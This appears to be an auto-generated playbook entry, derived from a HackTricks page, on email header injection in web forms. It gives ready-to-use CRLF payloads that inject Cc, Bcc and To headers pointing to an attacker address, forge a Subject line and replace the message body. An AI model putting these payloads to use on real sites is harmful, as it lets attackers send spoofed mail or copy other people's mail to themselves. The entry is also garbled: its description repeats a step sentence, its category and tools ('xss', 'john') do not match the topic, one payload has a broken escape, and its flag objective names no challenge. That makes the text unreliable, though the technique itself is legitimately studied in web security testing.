# Email Injections

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-71824B4D2AFD3155`
> Repository: shishirsub10/hacktricks
> Original path: pentesting-web/email-injections.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/email-injections.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Unknown
**Difficulty:** 

## Description

The message will be sent to the recipient and recipient1 accounts.

## Concept

The message will be sent to the recipient and recipient1 accounts.

## Objective

Reproduce the documented solution for Email Injections and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Inject Cc and Bcc after sender argument
- Inject argument
- Inject Subject argument
- Change the body of the message

## Tools

file, john

## Phases

### exploitation: Inject Cc and Bcc after sender argument

The message will be sent to the recipient and recipient1 accounts.

**Expected:** From:sender@domain.com%0ACc:recipient@domain.co,%0ABcc:recipient1@domain.com

### exploitation: Inject argument

The message will be sent to the original recipient and the attacker account.

**Expected:** From:sender@domain.com%0ATo:attacker@domain.com

### exploitation: Inject Subject argument

The fake subject will be added to the original subject and in some cases will replace it. It depends on the mail service behavior.

**Expected:** From:sender@domain.com%0ASubject:This is%20Fake%20Subject

### analysis: Change the body of the message

Inject a two-line feed, then write your message to change the body of the message.

**Expected:** From:sender@domain.com%0A%0AMy%20New%20%0Fake%20Message.

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `pentesting-web/email-injections.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/email-injections.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
